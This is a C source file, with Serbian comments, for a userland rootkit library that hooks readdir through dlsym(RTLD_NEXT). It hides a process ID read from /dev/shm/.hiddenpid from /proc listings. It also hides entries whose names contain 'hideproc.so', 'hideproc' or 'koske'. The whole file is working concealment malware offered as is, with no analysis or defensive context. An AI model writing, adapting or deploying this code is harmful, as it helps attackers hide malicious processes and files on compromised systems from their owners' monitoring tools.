#define _GNU_SOURCE
#include <dlfcn.h>
#include <dirent.h>
#include <string.h>
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

typedef struct dirent *(*readdir_t)(DIR *);

char hidden_pid[32] = {0};
const char *hidden_file = "hideproc.so";
const char *hidden_keyword = "koske";
const char *hidden_module = "hideproc";

void load_hidden_pid() {
    FILE *fp = fopen("/dev/shm/.hiddenpid", "r");
    if (fp) {
        if (fgets(hidden_pid, sizeof(hidden_pid), fp) != NULL) {
            hidden_pid[strcspn(hidden_pid, "\n")] = 0;
        }
        fclose(fp);
    }
}

struct dirent *readdir(DIR *dirp) {
    static readdir_t orig_readdir = NULL;
    if (!orig_readdir) {
        orig_readdir = (readdir_t)dlsym(RTLD_NEXT, "readdir");
    }

    struct dirent *entry;

    while ((entry = orig_readdir(dirp)) != NULL) {
        int fd = dirfd(dirp);
        char fd_path[256];
        snprintf(fd_path, sizeof(fd_path), "/proc/self/fd/%d", fd);

        char real_path[256];
        ssize_t len = readlink(fd_path, real_path, sizeof(real_path) - 1);
        if (len == -1) {
            // Ako nije uspeo, idi na sledeći entry
            continue;
        }
        real_path[len] = '\0';

        load_hidden_pid();

        // Ako čitamo /proc folder
        if (strcmp(real_path, "/proc") == 0) {
            if (hidden_pid[0] != '\0' && strcmp(entry->d_name, hidden_pid) == 0) {
                // Preskoči ovaj PID
                continue;
            }
        }

        // Sakrij fajlove i module koji sadrže ključne reči
        if (strstr(entry->d_name, hidden_file) != NULL) {
            continue;
        }
        if (strstr(entry->d_name, hidden_module) != NULL) {
            continue;
        }
        if (strstr(entry->d_name, hidden_keyword) != NULL) {
            continue;
        }

        // Ako nije ništa od navedenog, prikaži entry
        return entry;
    }

    // Ako nema više entry-ja
    return NULL;
}